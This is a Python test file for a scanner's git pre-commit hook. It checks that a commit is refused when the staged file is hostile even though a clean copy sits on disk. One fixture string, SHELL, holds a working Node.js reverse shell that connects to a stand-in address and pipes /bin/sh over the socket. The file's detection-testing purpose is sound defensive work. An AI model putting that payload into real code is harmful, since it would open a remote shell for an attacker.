"""BP-2-1: the installed pre-commit hook stops a commit whose staged content is hostile, through `git commit`.

The hook is the shim `Guard.install_hooks` writes, run by git itself. The scanner behind it is this tree's, reached
through a `cordon-scanner` command on the hook's path. A hostile file is staged and the clean version put back on
disk: a hook that read the working tree would pass, the index is what commits."""

from __future__ import annotations

import os
import shlex
import stat
import subprocess
import sys
from pathlib import Path

from cordon_scanner.engine.guard import HOOK_COMMANDS, Guard
from support import ROOT

SHELL = (
    "const net=require('net'),cp=require('child_process');"
    "const s=net.connect(4444,'203.0.113.9',()=>{const sh=cp.spawn('/bin/sh',[]);"
    "s.pipe(sh.stdin);sh.stdout.pipe(s);});\n"
)
CLEAN = "module.exports = (a, b) => a + b;\n"


class Hooked:
    def __init__(self, root: Path) -> None:
        self.root = root / "repo"
        self.root.mkdir()
        bin_dir = root / "bin"
        bin_dir.mkdir()
        program = bin_dir / "cordon-scanner"
        program.write_text(f'#!/bin/sh\nexec "{sys.executable}" -m cordon_scanner "$@"\n', "utf-8")
        program.chmod(program.stat().st_mode | stat.S_IXUSR)
        src = str(ROOT / "src")
        self.env = {
            **os.environ,
            "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
            "PYTHONPATH": src,
            "GIT_CONFIG_GLOBAL": os.devnull,
            "GIT_CONFIG_SYSTEM": os.devnull,
        }
        for args in (["init", "-q"], ["config", "user.email", "t@example.invalid"]):
            self.git(*args)
        self.git("config", "user.name", "t")
        Guard.install_hooks(self.root)

    def git(self, *args: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["git", *args], cwd=self.root, env=self.env, capture_output=True, text=True, check=False
        )

    def commits(self) -> int:
        return len(self.git("rev-list", "--all").stdout.split())


class TestTheInstalledPreCommitHook:
    def test_a_commit_of_a_clean_file_goes_through(self, tmp_path: Path) -> None:
        repo = Hooked(tmp_path)
        (repo.root / "index.js").write_text(CLEAN, "utf-8")
        repo.git("add", "index.js")
        done = repo.git("commit", "-q", "-m", "clean")
        assert done.returncode == 0, done.stderr
        assert repo.commits() == 1

    def test_a_staged_reverse_shell_with_the_clean_file_restored_on_disk_is_refused(
        self, tmp_path: Path
    ) -> None:
        repo = Hooked(tmp_path)
        (repo.root / "index.js").write_text(SHELL, "utf-8")
        repo.git("add", "index.js")
        (repo.root / "index.js").write_text(CLEAN, "utf-8")
        done = repo.git("commit", "-q", "-m", "poisoned")
        assert done.returncode != 0
        assert repo.commits() == 0

    def test_the_hooks_own_command_reads_the_index_not_the_disk(self, tmp_path: Path) -> None:
        """Run outside git's hook environment, so only the command's own mode can tell staged from on disk."""
        repo = Hooked(tmp_path)
        (repo.root / "index.js").write_text(SHELL, "utf-8")
        repo.git("add", "index.js")
        (repo.root / "index.js").write_text(CLEAN, "utf-8")
        argv = [sys.executable, "-m", "cordon_scanner", *shlex.split(HOOK_COMMANDS["pre-commit"])]
        done = subprocess.run(
            argv, cwd=repo.root, env=repo.env, capture_output=True, text=True, check=False
        )
        assert done.returncode == 1, done.stdout[-400:]
